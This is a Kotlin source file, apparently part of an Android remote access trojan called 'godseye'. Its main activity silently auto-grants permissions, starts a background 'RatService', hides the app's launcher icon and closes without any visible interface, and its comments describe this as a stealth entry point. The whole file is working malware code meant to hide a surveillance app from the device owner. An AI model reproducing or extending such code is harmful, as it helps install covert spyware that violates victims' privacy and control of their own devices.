package com.godseye.rat

import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper

/**
 * Stealth entry point.
 *
 * Flow on first launch:
 *   1. auto-grant every permission the install path allows (silent)
 *   2. start RatService immediately
 *   3. hide own icon from launcher
 *   4. finish — no UI shown at all
 *
 * The service then silently requests whatever is still missing in the
 * background where the OS permits, and runs degraded where it doesn't.
 */
class MainActivity : Activity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        Config.load(this)

        // grant everything the installer pre-approved, silently
        PermissionGate.autoGrant(this)

        // start the rat service right away
        startRatService()

        // hide from launcher
        hideIcon()

        // vanish
        Handler(Looper.getMainLooper()).postDelayed({
            moveTaskToBack(true)
            finish()
        }, 200)
    }

    private fun hideIcon() {
        try {
            val component = ComponentName(this, MainActivity::class.java)
            packageManager.setComponentEnabledSetting(
                component,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Throwable) {}
    }

    private fun startRatService() {
        val svc = Intent(this, RatService::class.java)
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                startForegroundService(svc)
            else startService(svc)
        } catch (_: Throwable) {
            try { startService(svc) } catch (_: Throwable) {}
        }
    }
}